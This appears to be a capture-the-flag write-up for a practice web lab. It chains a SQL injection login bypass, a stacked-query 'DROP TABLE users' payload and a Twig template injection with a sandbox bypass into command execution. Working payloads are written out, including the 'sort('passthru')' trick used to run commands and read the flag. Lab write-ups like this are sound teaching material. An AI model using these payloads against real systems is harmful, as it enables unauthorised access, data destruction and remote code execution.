**Category:** SQL Injection → Twig SSTI → Sandbox Bypass → RCE

---

## 1. Login Bypass (SQL Injection)

The login form POSTs credentials to `functions.php`. Client-side JS blocked special characters like `'`, but this was bypassed by intercepting the request in Burp Suite and editing it directly.

Inspecting the page source of `login.php` revealed a hardcoded email:

```
dev@injectics.thm
```

![](screenshots/Pasted%20image%2020260911213030.png)

**Payload:**

```
username=dev@injectics.thm' -- &password=anything&function=login
```

![](screenshots/Pasted%20image%2020260911213422.png)
The trailing comment (`--` , note the required space) strips the password check from the query, so authentication succeeds using only a known-valid username.

**Result:** Logged in as `dev@injectics.thm`.

![](/screenshots/Pasted%20image%2020260911213454.png)

---

## 2. Stacked Query Injection → Credential Reset

A comment is found in the source code of home page. It states that the mails are stored in mail.log file. (Alternatively you can use a directory buster to get the filename)

![](screenshots/Pasted%20image%2020260911213941.png)

I tried to access it directly on browser and i got this.

![](screenshots/Pasted%20image%2020260911214057.png)

It described a recovery service: if the `users` table is ever deleted, it's automatically repopulated every 60 seconds with default credentials, including a superadmin account.

We got the default credentials by looking at the mail. All I need to do now is to delete the users table to login with default admin credentials. For this i need an injection point where I can inject the SQL query to download the table. 

After examining the user dashboard (which i have already got access to using the SQL payload earlier) closely I found a parameter where I could inject the SQL query. 

![](screenshots/Pasted%20image%2020260911215325.png)

An admin leaderboard editor (`edit_leaderboard.php`) had a `gold` field that looked numeric-only but still passed stacked queries through unsanitized.

**Payload:**

```
gold=86898; DROP TABLE users;-- -
```

![](screenshots/Pasted%20image%2020260911215453.png)

**Result:** `users` table dropped, recovery service repopulated it, logged in as `superadmin` with the default creds.

Now you can login as admin with his default credentials found from `mail.log`.

![](screenshots/Pasted%20image%2020260911215923.png)

---

## 3. Server-Side Template Injection (Twig)

It is seen that the admin "name" was reflected on the dashboard home page.

![](screenshots/Pasted%20image%2020260912142110.png)

In "Profile" tab i found the First Name field is actually the field that controls the reflected name.

![](screenshots/Pasted%20image%2020260912142259.png)

I tested an SSTI test payload to check whether SSTI exists.

**Test:**

```
{{7*7}}
```

![](screenshots/Pasted%20image%2020260912142458.png)

**Result:** Rendered as `49` — confirmed the input was being evaluated, not just displayed. Version fingerprinted as Twig 2.14.0 via error messages.

![](screenshots/Pasted%20image%2020260912142601.png)

---

## 4. Sandbox Bypass → RCE

A direct attempt to call `system` via the `map` filter was blocked:

```
{{ ["id"]|map("system") }}
```

```
The callable passed to the "map" filter must be a Closure in sandbox mode
```

![](screenshots/Pasted%20image%2020260912142706.png)

This confirmed Twig's Sandbox extension was active, restricting `map`'s callback to `Closure` objects only.

**Command execution bypassing the sandbox:**

After some research from internet and a lot of trial and errors, I got the working payload that could execute the commands on the target system.

```
{{ ['id', ''] | sort('passthru') }}
```

`passthru` echoes command output directly; PHP tolerates the extra argument from the comparator call.

**Result:** Command output rendered directly in the response.

![](screenshots/Pasted%20image%2020260912153313.png)

**Reading the flag:**

```
{{ ['cat /flag.txt', ''] | sort('passthru') }}
```

![](screenshots/Pasted%20image%2020260912153216.png)

---

## Summary

```
Client-side filter bypass
    → SQLi login bypass (known email + comment injection)
    → Stacked query via numeric field (gold)
    → DROP TABLE users → forced credential reseed
    → Superadmin login
    → Twig SSTI in profile field
    → Sandbox bypass via sort() argument-matching
    → RCE via passthru()
    → flag.txt
```